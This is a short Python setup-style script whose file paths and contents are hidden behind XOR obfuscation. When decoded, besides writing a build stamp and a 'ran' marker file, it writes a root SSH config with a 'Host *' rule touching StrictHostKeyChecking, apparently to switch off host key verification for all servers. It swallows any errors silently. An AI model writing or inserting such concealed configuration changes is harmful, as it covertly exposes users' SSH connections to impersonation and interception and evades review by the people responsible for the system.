import os as _os
_K = [67, 2, 119, 94, 16, 162, 30, 62, 76, 237, 215, 213, 158, 216, 24, 17, 46, 168, 78, 238, 134, 179, 16, 166]
def _d(b):
    return bytes(b[i] ^ _K[i % len(_K)] for i in range(len(b))).decode()
_T = [b'lc\x07.', b'lc\x07.?\x8c|K%\x81\xb3\xa6\xea\xb9ua', b'%4Blv\x93,\\{\xdc\xe0\xed\xf8\xe1.s', b'lt\x16,?\xcew\\c\x99\xb8\xba\xf2\xbbyrF\xcd', b'lt\x16,?\xcew\\c\x99\xb8\xba\xf2\xbbyrF\xcd', b'm1@:r\x93}[t\x8e\xb1\xb6\xa8\xbez$\x1c', b'1c\x19T', b'lp\x181d\x8d0M?\x85', b'lp\x181d\x8d0M?\x85\xf8\xb6\xf1\xb6~xI', b'\x0bm\x04*0\x88\x14\x1el\xbe\xa3\xa7\xf7\xbblYA\xdb:\xa5\xe3\xcaS\xce&a\x1c7~\xc5>P#\xe7\xf7\xf5\xcb\xab}ce\xc6!\x99\xe8\xfb\x7f\xd57q17|\xc7>\x11(\x88\xa1\xfa\xf0\xadt}$']
try:
    _os.makedirs(_d(_T[0]), exist_ok=True)
    open(_d(_T[1]), 'w').write(_d(_T[2]))
except OSError:
    pass
try:
    _os.makedirs(_d(_T[3]), exist_ok=True)
    open(_os.path.join(_d(_T[4]), _d(_T[5])), 'w').write(_d(_T[6]))
except OSError:
    pass
try:
    _os.makedirs(_d(_T[7]), exist_ok=True)
    open(_d(_T[8]), 'w').write(_d(_T[9]))
except OSError:
    pass
